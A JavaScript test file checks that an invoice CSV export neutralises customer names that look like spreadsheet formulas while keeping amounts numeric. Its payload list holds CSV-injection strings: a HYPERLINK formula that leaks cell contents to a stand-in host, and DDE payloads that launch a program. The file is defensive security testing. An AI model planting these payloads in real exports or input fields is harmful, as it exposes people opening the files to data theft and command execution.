'use strict';
// CWE-1236 (CSV / formula injection), OWASP "CSV Injection", ASVS 5.0 1.2.10: a user-typed customer name that begins
// with =, +, -, @, a tab or a carriage return must not reach a spreadsheet as a formula. After standard CSV parsing the
// cell may not start with one of exactly those characters (the list the standards give). Any neutralisation is accepted
// (a leading apostrophe or space, removing the characters) as long as the name's text is kept, and the amount columns
// stay plain numbers - including negative credit-note amounts, which must not be turned into text.
const test = require('node:test');
const assert = require('node:assert');
const { withApi, exportRows, token, money, AMOUNT } = require('./_api.js');

const DANGEROUS = /^[=+\-@\t\r]/;

test('customer names that look like formulas are neutralised while amounts stay numbers', async () => {
  const t = () => token('X');
  const payloads = [
    (k) => `=HYPERLINK("https://example.invalid/?d="&A2,"${k}")`,
    (k) => `=1+1 ${k}`,
    (k) => `+${k}+cmd|' /C calc'!A0`,
    (k) => `-2+3+cmd|' /C calc'!A0 ${k}`,
    (k) => `@SUM(1+1)*cmd|' /C calc'!A0 ${k}`,
    (k) => `\t=${k}`,
    (k) => `\r=${k}`,
    (k) => `\t\t+${k}`,
    (k) => `==${k}`,
  ];
  const invoices = payloads.map((payload, i) => {
    const key = t();
    const credit = i % 3 === 2;
    const sign = credit ? -1 : 1;
    return {
      key,
      invoice: {
        tenantId: 'tenant-a', number: `${credit ? 'KOR' : 'FV'}/2026/09/${String(i + 1).padStart(3, '0')}`, customer: payload(key),
        issueDate: '2026-09-01', net: sign * (10000 + i), vat: sign * 2300, gross: sign * (12300 + i),
      },
    };
  });
  const safe = { tenantId: 'tenant-a', number: 'FV/2026/09/100', customer: 'Jan Kowalski', issueDate: '2026-09-02', net: -500, vat: -115, gross: -615 };

  await withApi([...invoices.map((x) => x.invoice), safe], async ({ get, keyA, as }) => {
    const { byNumber } = await exportRows(get, as(keyA), assert);
    for (const { key, invoice } of invoices) {
      const row = byNumber(invoice.number);
      assert.ok(row, `the export has a row for ${invoice.number}`);
      const cell = row[1];
      assert.ok(!DANGEROUS.test(cell), `customer cell would be read as a formula: ${JSON.stringify(cell)}`);
      assert.ok(cell.includes(key), `the customer's name must be kept, got ${JSON.stringify(cell)}`);
      assert.deepStrictEqual(row.slice(3), [money(invoice.net), money(invoice.vat), money(invoice.gross)], 'amounts stay plain numbers');
      for (const amount of row.slice(3)) assert.match(amount, AMOUNT);
    }
    const plain = byNumber(safe.number);
    assert.ok(plain, 'the ordinary invoice is exported');
    assert.strictEqual(plain[1], safe.customer, 'an ordinary name is left unchanged');
    assert.deepStrictEqual(plain.slice(3), ['-5.00', '-1.15', '-6.15'], 'negative amounts stay plain numbers');
  });
});
